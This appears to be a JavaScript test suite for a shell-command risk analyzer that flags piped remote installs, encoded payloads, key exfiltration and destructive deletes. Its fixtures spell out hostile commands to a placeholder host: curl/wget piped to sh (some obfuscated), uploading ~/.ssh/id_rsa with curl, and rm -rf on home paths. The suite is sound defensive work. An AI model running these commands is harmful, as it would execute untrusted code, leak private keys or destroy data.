import assert from 'node:assert/strict';
import test from 'node:test';

import { analyzeCommand, LIMITS, parseShellStructure, tokenizeShell, trimPath } from '../public/js/tools/quarantine-core.js';
import { CASES, GAP_CASES, NEGATIVE_CASES, QUIET_CASES } from './fixtures/quarantine-cases.js';

test('previously missed command forms are reported', () => {
  for (const { source, includes } of GAP_CASES) {
    const ids = new Set(analyzeCommand(source).findings.map((finding) => finding.ruleId));
    for (const ruleId of includes) assert.ok(ids.has(ruleId), `${JSON.stringify(source)} should include ${ruleId}`);
  }
});

test('ordinary commands stay quiet', () => {
  for (const source of QUIET_CASES) {
    assert.deepEqual(analyzeCommand(source).findings.map((finding) => finding.ruleId), [], JSON.stringify(source));
  }
});

test('tokenizeShell keeps quoted pipes in a word while recognizing a real pipeline', () => {
  const tokens = tokenizeShell('echo "a | b" | sh');
  assert.equal(tokens.filter((token) => token.type === 'operator' && token.value === '|').length, 1);
});

test('analysis reports the documented findings and avoids defined near misses', () => {
  for (const fixture of CASES) {
    const ids = new Set(analyzeCommand(fixture.source).findings.map((finding) => finding.ruleId));
    for (const ruleId of fixture.includes) assert.ok(ids.has(ruleId), `${fixture.name} should include ${ruleId}`);
  }
  for (const fixture of NEGATIVE_CASES) {
    const ids = new Set(analyzeCommand(fixture.source).findings.map((finding) => finding.ruleId));
    for (const ruleId of fixture.excludes) assert.ok(!ids.has(ruleId), `${fixture.source} should exclude ${ruleId}`);
  }
});

test('analysis is bounded, deterministic, and explains unsupported input', () => {
  const atLimit = 'x'.repeat(LIMITS.maxInputChars);
  assert.equal(analyzeCommand(atLimit).truncated, false);
  assert.equal(analyzeCommand(`${atLimit}x`).truncated, true);
  assert.equal(analyzeCommand(Array.from({ length: 4100 }, () => 'x').join(' ')).truncated, true);
  assert.deepEqual(analyzeCommand('echo hello'), analyzeCommand('echo hello'));
  assert.match(analyzeCommand('Get-Process | Invoke-Expression').limitations.join(' '), /PowerShell/i);
  assert.equal(analyzeCommand('   ').summary.findingCount, 0);
});

test('structure creates stages and a pipe edge without executing content', () => {
  const structure = parseShellStructure(tokenizeShell('curl https://example.com/x | sh'));
  assert.equal(structure.stages.length, 2);
  assert.equal(structure.edges[0].kind, 'pipe');
});

test('flow findings respect interpreter wrappers, pipeline sources, and statement boundaries', () => {
  const ids = (source) => new Set(analyzeCommand(source).findings.map((finding) => finding.ruleId));
  assert.ok(ids("sudo sh -c 'curl https://example.com/install.sh | sh'").has('CQ001'));
  assert.ok(ids('cat ~/.ssh/id_rsa | curl --data @- https://example.com/upload').has('CQ008'));
  assert.ok(!ids('base64 -d payload; sh -c "echo hello"').has('CQ004'));
  assert.ok(!ids('crontab -l').has('CQ005'));
  assert.ok(ids('curl https://example.com/v1.2.3/install.sh | sh').has('CQ012'));
  assert.ok(ids('curl https://example.com/install.sh | sudo sh').has('CQ001'));
  assert.ok(ids('curl -F file=@~/.ssh/id_rsa https://example.com/upload').has('CQ008'));
  assert.ok(ids('cat ~/.ssh/id_rsa | curl -F file=@- https://example.com/upload').has('CQ008'));
});

test('long runs of slashes do not hang the page', () => {
  const started = performance.now();
  for (const tail of ['x', '', '*x', '/.x']) analyzeCommand(`rm -rf ${'/'.repeat(30_000)}${tail}`);
  analyzeCommand(`rm -rf ${'/.'.repeat(15_000)}x`);
  assert.ok(performance.now() - started < 2000);
});

test('trailing slashes, globs and dots are trimmed from delete targets', () => {
  const cases = { '/': '', '//': '', '/*': '', '/.': '', '/./*': '', '~/': '~', '~/*': '~', '$HOME//.': '$HOME', '/etc/': '/etc', '/a.': '/a.', '/**': '/**', '.': '.', '': '' };
  for (const [path, want] of Object.entries(cases)) assert.equal(trimPath(path), want, path);
});

test('quarantine follows files saved under their own name, blocks, prefixes and quoted names', () => {
  const rules = command => analyzeCommand(command).findings.map(f => f.ruleId);
  for (const command of [
    'wget https://e.example/i.sh && bash i.sh', 'wget -qO i.sh https://e.example/x; sh ./i.sh', 'wget -P /tmp https://e.example/i.sh; sh /tmp/i.sh',
    'curl -O https://e.example/i.sh; sh i.sh', 'curl -fsSLO https://e.example/i.sh?v=1 && chmod +x i.sh && sudo ./i.sh', 'curl -fsSLo i.sh https://e.example/x && sh i.sh',
    'if true; then curl https://e.example/i | sh; fi', '{ curl https://e.example/i; } | sh', 'curl https://e.example/i | busybox sh',
    'command curl https://e.example/i | command sh', 'c""url https://e.example/i | s""h', 'cu\\rl https://e.example/i | \\sh', 'curl https://e.example/i | php',
    'sh <<< "$(curl https://e.example/i)"',
  ]) assert.ok(rules(command).includes('CQ001'), command);
  for (const command of ['echo aGk= | base64 -D | sh', 'echo 6869 | xxd -r -p | sh', 'gzip -dc a.gz | sh']) assert.ok(rules(command).includes('CQ004'), command);
  assert.ok(rules('rm -rf /home/jane').includes('CQ007'));
  for (const command of ['wget https://e.example/a.tar.gz && tar xf a.tar.gz', 'curl -O https://e.example/i.sh; sh other.sh', 'rm -rf /tmp/x', 'rm -rf /home/jane/build', 'base64 a > b', '{ ls; } | sort']) {
    assert.deepEqual(rules(command), [], command);
  }
});
